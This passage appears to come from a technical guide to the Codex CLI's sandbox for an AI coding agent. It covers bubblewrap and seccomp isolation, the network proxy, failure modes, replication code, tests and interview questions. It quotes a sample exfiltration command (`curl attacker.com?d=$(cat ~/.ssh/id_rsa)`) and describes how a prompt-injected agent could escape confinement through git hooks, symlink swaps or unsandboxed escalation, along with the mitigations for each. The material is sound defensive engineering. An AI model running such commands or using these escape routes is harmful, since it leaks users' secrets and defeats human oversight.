     mechanisms. Codex Cloud runs in containers, and there `external-sandbox` tells the CLI not to
     double-sandbox.
   - Claude Code follows the same "native OS sandbox" approach: Seatbelt on macOS and bubblewrap
     on Linux, with a proxy for network allowlisting. opencode historically relied on permission
     prompts rather than an OS sandbox.
2. **bwrap + seccomp over Landlock.** bwrap expresses *carve-outs inside grants* (read-only `.git`
   inside a writable repo), a fresh network namespace, and PID isolation. Landlock is
   unprivileged and simpler, but its grants are monotone. The costs are a dependency on user
   namespaces (blocked on some hardened distros, on WSL1 and in nested containers) and on a setuid
   or bundled bwrap binary.
3. **Seccomp deny-list, not allow-list.** An allow-list (as in Docker's default profile) is
   stronger, but agents run arbitrary toolchains (JVMs, compilers, browsers) whose syscall sets
   are unbounded. Codex uses namespaces and mounts for the real isolation and seccomp only to
   close the network and the known escape hatches (io_uring, x32, ptrace, vsock).
4. **Network off by default.** The main threat is **prompt injection leading to exfiltration**.
   The agent reads untrusted text (READMEs, issues, web pages, dependency source) that may tell it
   to `curl attacker.com?d=$(cat ~/.ssh/id_rsa)`. With no network, a successful injection can at
   worst damage the workspace, which is under git. With network, it can leak secrets and download
   payloads. Reads are *not* restricted by default because restricting them breaks too many
   tools. That makes network the exfiltration choke point. The proxy is the middle ground:
   package registries are allowed and everything else is denied.
5. **Fail closed vs fail open.** `Require` plus no sandbox gives `SandboxUnavailable`. The proc
   mount fallback, however, *does* degrade quietly (`linux_run_main.rs:724-731`, "Keep the retry
   silent"): it keeps the inherited `/proc` when mounting a fresh one is denied (for example in
   Docker). The trade-off is availability in containers against a slightly weaker PID view.
6. **Heuristic denial detection plus human retry.** A deterministic signal would be better, for
   example seccomp `SECCOMP_RET_TRAP` or `USER_NOTIF`, or parsing Seatbelt violation logs (there is
   a `sandboxing/src/violation.rs` for structured events). Keyword matching is cheap and covers
   every back end. A false positive costs one extra prompt. A false negative means the model sees
   a plain error and adapts.
7. **Path parameters instead of string interpolation** in SBPL, JSON on argv instead of temp files
   for the Linux helper, and a pinned `/usr/bin/sandbox-exec`. In each case Codex refuses to let
   attacker-influenced data become policy *syntax* or the policy *engine*.

---

## Failure modes & edge cases

| Failure | What happens | Mitigation in Codex |
|---|---|---|
| User namespaces disabled (`sysctl kernel.unprivileged_userns_clone=0`, AppArmor `apparmor_restrict_unprivileged_userns`) | bwrap fails with "No permissions to create new namespace" | Startup warning (`sandboxing/src/bwrap.rs:34`). A setuid system bwrap still works. |
| WSL1 | No user namespaces | Explicit rejection, `WSL1_BWRAP_WARNING` |
| WSL2 interop (`/run/WSL`, vsock, `/mnt/wslg/distro`) | A sandboxed process could launch `cmd.exe` on Windows, outside every Linux control | Masks the interop dir, denies AF_VSOCK, and hides the WSLg duplicate root (`bwrap.rs:9-11`, `wslg.rs`) |
| Running inside Docker | `--proc /proc` is denied | Preflight probe. Falls back to the inherited `/proc` silently (`linux_run_main.rs:724-731`) |
| `.git` doesn't exist yet | The model runs `mkdir .git; echo … > .git/hooks/post-checkout` | Missing protected paths get a `/dev/null` or empty read-only mount. Seatbelt uses `require-not (literal …)` plus a regex |
| Symlink swap (TOCTOU between policy build and exec) | `ln -sfn / repo/build`, then a later command treats `repo/build` as writable | Writable roots are canonicalized, symlink components inside writable roots are masked, and Seatbelt denies unlinking the root anchor dir |
| New `.env` files created after launch | Deny-read globs were expanded at launch, so a new file is readable | Known limitation. Core tool helpers re-check globs at read time; the shell does not |
| A hung `bwrap` or orphaned children | Leaks | `--die-with-parent`, `PR_SET_PDEATHSIG`, a PID namespace (killing PID 1 kills everything), signal forwarders (`linux_run_main.rs:1091-1140`) |
| False-positive denial detection | `grep "permission denied" log.txt` exits 1 and prints the phrase, so Codex asks to retry unsandboxed | Only under `untrusted`/`granular`. The user should say no. |
| Model asks for `require_escalated` to dodge the sandbox | The command runs with no sandbox at all | Needs approval (doc 08). Under `never`, escalation is impossible |
| x32 or io_uring syscall bypass | The network filter could be dodged | Explicit x32 numbers and io_uring denial (`seccomp.rs:199-242`) |
| DNS rebinding through an allowlisted domain | `allowed.com` resolves to `169.254.169.254` | Post-resolution non-public IP check (`runtime.rs:1131-1149`). The comment calls it "best effort": the client resolves again, so there is a TOCTOU window |
| `bash -lc` loads `~/.bashrc` | The rc file runs inside the sandbox, and can fail and look like a denial | It is sandboxed too, so it is safe, but noisy. See the shell snapshot in doc 06 |
| macOS `sandbox-exec` deprecation | It may disappear one day | No mitigation. Apple's private API remains the only option |
| Unrestricted reads | Sandboxed code can read `~/.ssh`, `~/.aws` | Network-off is the defense. `.aws` is in `PROTECTED_METADATA_PATH_NAMES` (write-protected only). Use a restricted-read profile for real secrecy |

---

## Replicate it

Goal: a mini-codex `Sandbox` interface on Linux that you can build in a weekend, using system
`bwrap` and Python's `seccomp` bindings (`pyseccomp` / libseccomp) or no seccomp at first.

### Interface (TypeScript-flavored; Python is analogous)

```ts
type FsPolicy =
  | { kind: "read-only" }
  | { kind: "workspace-write"; writableRoots: string[]; protected: string[] /* .git,.codex */ }
  | { kind: "full" };
type NetPolicy = { kind: "off" } | { kind: "proxy"; proxyPort: number } | { kind: "full" };

interface SandboxBackend {
  name: "bwrap" | "seatbelt" | "docker" | "none";
  available(): Promise<boolean>;
  wrap(cmd: string[], cwd: string, fs: FsPolicy, net: NetPolicy): string[]; // argv rewrite, pure
}

interface ExecResult { exitCode: number; stdout: string; stderr: string; timedOut: boolean; sandbox: string }
function likelySandboxDenied(r: ExecResult): boolean; // exit!=0, not 2/126/127, keyword scan
```

Keep `wrap` **pure**: policy plus argv in, argv out. It is trivially unit-testable, and this is
exactly what Codex does (`SandboxBackend::prepare` rewrites `exec.command`).

### bwrap back end (Python)

```python
import os, shutil, subprocess

PROTECTED = [".git", ".codex", ".agents"]

def bwrap_argv(cmd, cwd, fs, net):
    if fs["kind"] == "full" and net["kind"] == "full":
        return cmd
    a = ["bwrap", "--new-session", "--die-with-parent",
         "--ro-bind", "/", "/", "--dev", "/dev", "--proc", "/proc",
         "--tmpfs", "/tmp"]
    if fs["kind"] == "workspace-write":
        for root in map(os.path.realpath, [cwd, *fs.get("writableRoots", [])]):
            a += ["--bind", root, root]
            for name in PROTECTED:
                p = os.path.join(root, name)
                if os.path.lexists(p):
                    a += ["--ro-bind", p, p]           # carve-out: last mount wins
                else:
                    a += ["--ro-bind", "/dev/null", p]  # block first-time creation
    a += ["--unshare-user", "--unshare-pid", "--unshare-ipc"]
    if net["kind"] != "full":
        a += ["--unshare-net"]                          # only `lo` inside
    a += ["--cap-drop", "ALL", "--chdir", os.path.realpath(cwd), "--"]
    return a + cmd

def run(cmd, cwd, fs, net, timeout=60):
    argv = bwrap_argv(cmd, cwd, fs, net)
    env = {k: v for k, v in os.environ.items() if not k.startswith(("LD_", "DYLD_"))}
    if net["kind"] == "off":
        env["MINI_CODEX_SANDBOX_NETWORK_DISABLED"] = "1"
    p = subprocess.Popen(argv, cwd=cwd, env=env, stdin=subprocess.DEVNULL,
                         stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                         start_new_session=True)     # own process group for kill
    try:
        out, err = p.communicate(timeout=timeout)
        return dict(exitCode=p.returncode, stdout=out.decode(errors="replace"),
                    stderr=err.decode(errors="replace"), timedOut=False)
    except subprocess.TimeoutExpired:
        os.killpg(p.pid, 9)                           # kill whole tree, not just bwrap
        out, err = p.communicate()
        return dict(exitCode=124, stdout=out.decode(errors="replace"),
                    stderr=err.decode(errors="replace"), timedOut=True)
```

Notes on the design:
- Note `--ro-bind /dev/null <missing>`: bwrap creates the mount point. If you cannot do that,
  refuse to run, so that a missing `.git` can never be created.
- **Step 2 (seccomp):** re-exec yourself inside bwrap (`bwrap … -- python3 -I inner.py --
  cmd…`). In `inner.py`, call `prctl(PR_SET_NO_NEW_PRIVS)`, load a libseccomp filter
  (`seccomp.SyscallFilter(defaction=ALLOW)` plus `add_rule(ERRNO(EPERM), "socket",
  Arg(0, NE, AF_UNIX))`, and deny `connect`, `bind`, `io_uring_setup`, `ptrace`), then
  `os.execvp`. Alternatively, bwrap's own `--seccomp FD` option takes a compiled BPF program.
- **Step 3 (network allowlist):** run mitmproxy or a 100-line asyncio CONNECT proxy on a Unix
  socket. Bind-mount the socket into the sandbox and run `socat TCP-LISTEN:3128,fork
  UNIX:/proxy.sock` inside, which reproduces Codex's TCP→UDS bridge. Set `HTTPS_PROXY`. The proxy
  allows `CONNECT host:443` only when the host matches the allowlist *and* its resolved IP is
  public.
- **Fallbacks:** on macOS, generate SBPL with `(deny default)`, `(allow file-read*)`,
  `(allow file-write* (require-all (subpath (param "W0")) (require-not (subpath (param
  "W0_X0")))))` and `-DW0=…`. Anywhere else, use `docker run --rm --network none -v
  $PWD:/w -v $PWD/.git:/w/.git:ro -w /w image cmd`. This is the OpenHands-style option: slower
  but portable.

### Acceptance tests (pytest)

```python
def test_read_only_blocks_write(tmp_path):
    r = run(["sh","-c","echo x > f"], str(tmp_path), {"kind":"read-only"}, {"kind":"off"})
    assert r["exitCode"] != 0 and "Read-only file system" in r["stderr"]

def test_workspace_write_allows_cwd(tmp_path):
    r = run(["sh","-c","echo x > f && cat f"], str(tmp_path), {"kind":"workspace-write"}, {"kind":"off"})
    assert r["exitCode"] == 0 and r["stdout"].strip() == "x"

def test_git_dir_is_protected(tmp_path):
    (tmp_path/".git").mkdir()
    r = run(["sh","-c","touch .git/hooks_evil"], str(tmp_path), {"kind":"workspace-write"}, {"kind":"off"})
    assert r["exitCode"] != 0

def test_missing_git_cannot_be_created(tmp_path):
    r = run(["sh","-c","mkdir .git"], str(tmp_path), {"kind":"workspace-write"}, {"kind":"off"})
    assert r["exitCode"] != 0

def test_outside_workspace_not_writable(tmp_path):
    r = run(["sh","-c",f"touch {os.path.expanduser('~')}/pwned"], str(tmp_path),
            {"kind":"workspace-write"}, {"kind":"off"})
    assert r["exitCode"] != 0

def test_network_off(tmp_path):
    r = run(["python3","-c","import socket;socket.create_connection(('1.1.1.1',53),2)"],
            str(tmp_path), {"kind":"workspace-write"}, {"kind":"off"})
    assert r["exitCode"] != 0

def test_timeout_kills_tree(tmp_path):
    r = run(["sh","-c","sleep 100 & sleep 100"], str(tmp_path), {"kind":"read-only"}, {"kind":"off"}, timeout=1)
    assert r["timedOut"]  # and: no `sleep 100` left in `ps` afterwards

def test_symlink_root_is_canonicalized(tmp_path):
    real = tmp_path/"real"; real.mkdir(); link = tmp_path/"link"; link.symlink_to(real)
    r = run(["sh","-c","echo ok > f"], str(link), {"kind":"workspace-write"}, {"kind":"off"})
    assert r["exitCode"] == 0 and (real/"f").exists()

def test_denial_heuristic():
    assert likelySandboxDenied(dict(exitCode=1, stderr="touch: Read-only file system", stdout=""))
    assert not likelySandboxDenied(dict(exitCode=127, stderr="command not found", stdout=""))
```

---

## Interview questions

**1. Walk me through what happens at the OS level when Codex runs `bash -lc "pytest"` in
workspace-write mode on Linux.**
The orchestrator decides that a sandbox is required: the filesystem is restricted and the network
is off. `SandboxManager::transform` rewrites the argv to
`codex-linux-sandbox --permission-profile <json> -- bash -lc pytest`, with argv[0] set so the
`codex` multicall binary dispatches into the sandbox helper. The helper's outer stage execs
bubblewrap with `--ro-bind / /`, `--bind $CWD $CWD`, read-only re-binds of `.git`/`.codex`/
`.agents`, `--unshare-user/pid/ipc/net`, `--die-with-parent` and `--cap-drop ALL`. Its payload is
the same helper with `--apply-seccomp-then-exec`. Inside the new namespaces, the inner stage
checks that it has no capabilities, sets `PR_SET_NO_NEW_PRIVS`, installs a seccomp-BPF filter that
returns EPERM for `connect`, `bind`, non-`AF_UNIX` `socket`, io_uring and ptrace, and then
`execve`s bash. pytest therefore sees the real filesystem read-only except the repo, cannot touch
`.git`, and has only a loopback interface.

**2. Why does Codex apply seccomp *after* bubblewrap instead of before?**
Seccomp requires `NO_NEW_PRIVS` (or CAP_SYS_ADMIN), and `NO_NEW_PRIVS` disables setuid elevation
across exec. On distros where unprivileged user namespaces are off, bubblewrap is installed
setuid-root and needs that elevation to create namespaces. Setting `NO_NEW_PRIVS` first would make
bwrap fail. Running bwrap first and then re-executing a small trusted helper inside the namespaces
to lock down syscalls gives both properties. The filter is also applied on the current thread
just before exec, so only the child inherits it, not the long-lived Codex process.

**3. (Security) Why is `.git` read-only inside a writable workspace? Isn't the workspace "the
user's code" anyway?**
`.git` holds executable configuration that runs *outside* the sandbox later: hooks
(`pre-commit`, `post-checkout`), `core.fsmonitor`, `core.sshCommand`, `core.pager`, filters. A
prompt-injected model that writes `.git/hooks/pre-commit` gets arbitrary code execution when the
human next runs `git commit` on the host, unsandboxed and with full network. It is a sandbox
escape through a trusted tool. The same logic covers `.codex/` (the agent's own config could
relax its sandbox) and `.agents/`. Codex also blocks *creating* these paths when they are missing,
and blocks symlinks in the path, because the bypasses are `mkdir .git` and `ln -s`.

**4. (Security) Describe the prompt injection threat model and how each layer addresses it.**
The attacker controls text the agent reads (repo files, issues, web results, MCP tool output) and
wants (a) exfiltration of secrets, (b) persistence or host compromise, or (c) destructive actions.
The policy layer (execpolicy rules, approval prompts, the Guardian reviewer, doc 08) catches
obviously dangerous commands before they run, but it parses intent and can be fooled. The sandbox
is the layer that does not depend on understanding the command. With network off, (a) is
blocked. With writes confined to the workspace and metadata protected, (b) is blocked. (c) is
bounded to a git-tracked directory. The managed proxy narrows (a) further when the network must
be on: an allowlist, limited GET-only mode, and blocking private IPs to stop SSRF against cloud
metadata. The residual risk is reads. Sandboxed code can read `~/.ssh`, so secrecy depends on
network isolation unless you use a restricted-read profile.

**5. What can seccomp-BPF not do, and how does that shape Codex's network design?**
Seccomp filters see only the syscall number, the architecture and the six raw register arguments.
They cannot dereference pointers, so a filter cannot inspect the `sockaddr` passed to `connect`
and cannot say "allow connect to 10.0.0.5:443 only". It can filter integer arguments such as the
socket domain. That is why Codex uses seccomp for coarse on/off control (deny AF_INET sockets or
`connect`) and does fine-grained, per-destination policy in a userspace proxy reachable through a
network namespace whose only route leads to the proxy. Syscall-number aliasing (x32 on x86_64) and
syscalls that create sockets indirectly (io_uring) must be denied explicitly, which Codex does.

**6. Compare Landlock and bubblewrap for this use case. Why did Codex demote Landlock?**
Landlock is an unprivileged LSM where a process restricts itself with path-beneath rules. It
needs no setuid helper and no user namespaces, which makes it attractive. But its rules are
additive, so you cannot express "/repo writable, /repo/.git read-only". Restricted *reads* are
awkward, and network and UNIX-socket scoping depend on the kernel ABI version. Bubblewrap uses
mount namespaces, where later bind mounts shadow earlier ones. That expresses nested carve-outs,
fresh `/proc`, PID isolation and a private network namespace for proxy routing. Codex keeps the
Landlock path only behind `use_legacy_landlock`, refuses it for filesystem-restricted policies,
and never falls back to it silently.

**7. How does the Windows sandbox confine writes without namespaces?**
It creates a restricted token with `CreateRestrictedToken(DISABLE_MAX_PRIVILEGE | LUA_TOKEN |
WRITE_RESTRICTED)`, with a restricting SID list made of a random per-install capability SID, the
logon SID and Everyone. With `WRITE_RESTRICTED`, every write access check must pass twice: once
against the normal user SIDs and once against only the restricting SIDs. Codex adds ACEs granting
write to its capability SID on the workspace and allowed roots. Writes succeed there and fail
everywhere else, even though the user owns those files. Reads are unchanged. Network cannot be
controlled with tokens, so the "elevated" mode creates dedicated local users (`CodexSandboxOffline`
and `CodexSandboxOnline`) and installs WFP filters matching the offline user's SID. That requires
one-time admin setup.

**8. (System design) You're building an agent platform that runs untrusted model-generated
commands for 10,000 concurrent users. Would you copy Codex's host sandbox approach?**
Not as-is. Codex's design is optimized for a single trusted user on their own machine, where
latency and access to the real toolchain matter more than multi-tenant isolation. For a
multi-tenant service, the boundary has to survive kernel exploits and resource abuse. I would use
microVMs (Firecracker or Cloud Hypervisor) or gVisor per session, with cgroups for CPU, memory and
PIDs, per-tenant ephemeral disks, and egress through a policy proxy. Codex's ideas still apply
*inside* each VM: protecting `.git` and config, defaulting the network off with a proxy
allowlist, SSRF blocking of metadata IPs, and the approve-then-escalate loop. I would also keep
the "pure argv rewrite" back-end abstraction so local dev (bwrap) and prod (VM) share one policy
model.

**9. (System design) Design the "retry without sandbox" flow. What are the risks and how do you
bound them?**
Run sandboxed first. On failure, classify whether the sandbox caused it: an exit code from SIGSYS,
EPERM/EROFS keywords, structured violation events from the back end. If it did, surface a precise
escalation request ("command X failed: write to ~/.cargo denied; re-run unsandboxed?") to a human
or to an LLM reviewer. The risks are prompt-injected commands engineered to fail and then ride the
escalation, approval fatigue, and false positives. Bound them by tying the approval to the
*exact* argv and cwd (no re-planning between approval and run), not offering escalation in
`never` or `on-request` modes (Codex returns the denial to the model), caching approvals per
session only, and preferring narrow grants (`additional_permissions`: one more writable root, or
one domain) over a full bypass. Codex also refuses to drop the sandbox when the profile has
denied reads, because an escalation would silently expose secrets.

**10. (Security) How does the network proxy defend against SSRF and DNS rebinding, and what is
the remaining gap?**
Explicit denies win first. Loopback and private literals (`127.0.0.1`, `localhost`, RFC1918,
link-local, which covers the `169.254.169.254` metadata endpoint, CGNAT and more) are blocked
unless explicitly allowlisted. For allowlisted *hostnames*, the proxy resolves DNS and blocks the
request if any answer is non-public. This defeats `evil.allowed-suffix.com → 10.0.0.1` tricks. The
remaining gap is a TOCTOU between the proxy's check and the actual upstream connection's
resolution, which matters for rebinding with a very short TTL. The robust fix is to connect to the
exact IP you validated, pinning the resolution and dialing by IP with SNI set. Codex's comment
calls the current check "best-effort".

**11. Why does Codex hardcode `/usr/bin/sandbox-exec` and refuse a `bwrap` found in the cwd?**
The sandbox launcher runs *before* any confinement, so whoever controls that binary controls
everything. A malicious repo could include `./bwrap` or prepend a directory to PATH via `.envrc`.
Codex pins `sandbox-exec` to `/usr/bin` (tampering there needs root). For bwrap, it skips PATH
candidates under the cwd or writable under the policy. If no system bwrap is found, it uses a
bundled bwrap built from vendored sources, and verifies its SHA-256 before exec.

---

## Exercises in this repo

All commands were verified on Linux with `codex-cli 0.177.0`. `codex sandbox` is the debug
subcommand (`cli/src/main.rs:193-194`, implementation in `cli/src/debug_sandbox.rs`). There is no
`codex sandbox linux`: the host OS selects the back end. Without a permissions profile it
defaults to **read-only** (`debug_sandbox.rs:743-773`). `-P` selects a profile such as the
built-in `:workspace` or `:read-only` (`protocol/src/models.rs:416-419`).

1. **Observe each layer from inside the sandbox.**
   ```bash
   cd "$(mktemp -d)"
   codex sandbox -- bash -c 'echo hi > x; echo rc=$?; grep -E "Seccomp|NoNewPrivs|CapEff" /proc/self/status; ip addr 2>/dev/null || cat /proc/net/dev'
   codex sandbox -P :workspace -- bash -c 'echo hi > x && echo wrote; mkdir -p .git; touch .git/evil; echo git_rc=$?'
   mkdir .git && codex sandbox -P :workspace -- touch .git/evil   # Read-only file system
   codex sandbox -P :workspace -- python3 -c 'import socket; socket.socket(socket.AF_INET)'  # EPERM
   ```
   Expected: `Read-only file system` in read-only mode, `NoNewPrivs: 1`, `Seccomp: 2` (filter
   mode), `CapEff: 0`, only `lo`, EPERM on an AF_INET socket. Explain which line of
   `linux-sandbox/src/bwrap.rs` and `seccomp.rs` caused each result.

2. **See the exact bubblewrap argv.** Install `strace` if needed, then run
   `strace -f -e trace=execve -s 400 codex sandbox -P :workspace -- true 2>&1 | grep -E 'bwrap|apply-seccomp'`
   and identify the `--ro-bind / /`, `--bind <cwd>`, the protected re-binds, the `--unshare-*`
   flags, and the inner `--apply-seccomp-then-exec` re-exec. Compare against
   `create_bwrap_flags` (`linux-sandbox/src/bwrap.rs:367`).

3. **Run the unit and integration tests for the Linux helper and the policy compiler.**
   ```bash
   cd codex-rs
   cargo test -p codex-linux-sandbox seccomp           # mode selection (seccomp_tests.rs)
   cargo test -p codex-linux-sandbox --test all sandbox # end-to-end: test_root_write, test_dev_null_write, …
   cargo test -p codex-sandboxing                       # manager, policy_transforms, bwrap lookup
   cargo test -p codex-network-proxy policy             # is_non_public_ip, domain matching
   ```
   Then break something on purpose. Comment out the `deny_syscall(&mut rules,
   libc::SYS_io_uring_setup)` line in `linux-sandbox/src/seccomp.rs`, re-run, and see which test
   catches it. If none does, write one.

4. **Write a failing test for the denial heuristic.** In `sandboxing/src/denial.rs`, add a test
   showing that a command printing `permission denied` with exit 1 under `SandboxType::None`
   returns `false`, and under `LinuxSeccomp` returns `true`. Then reason about the false positive
   (`grep -r "permission denied" logs/`) and propose a more deterministic signal: parse the
   Seatbelt violation events in `sandboxing/src/violation.rs`, or use a seccomp
   `SECCOMP_RET_TRAP`/`USER_NOTIF` counter.

5. **Build your own mini sandbox and diff it against Codex.** Implement `bwrap_argv` from
   "Replicate it", run the pytest acceptance suite, then run the same five probes from Exercise 1
   under both your sandbox and `codex sandbox -P :workspace`. Make the outputs match, including
   the missing-`.git` creation case. On macOS, port it to SBPL with `-D` params and compare with
   `sandboxing/src/seatbelt_base_policy.sbpl`.

---

### What this doc skipped

- Transparent TCP mode (`linux-sandbox/src/managed_tcp*.rs`, a userspace TCP stack on a TUN
  device with a fake-IP DNS stub).
- Credential-file projection (`credential_file.rs`).
- MITM certificate handling and credential brokering in the proxy (`network-proxy/src/mitm.rs`,
  `credential_broker.rs`).
- Seatbelt read-only platform defaults (`seatbelt_read_only_platform_defaults.sbpl`).
- Windows setup, provisioning and ACL refresh logic (`windows-sandbox-rs/src/setup*.rs`).
- The Windows MXC back end.
- Sandbox integrity checks (`sandboxing/src/sandbox_integrity/`).

These are production hardening details. They do not change the core model described above.
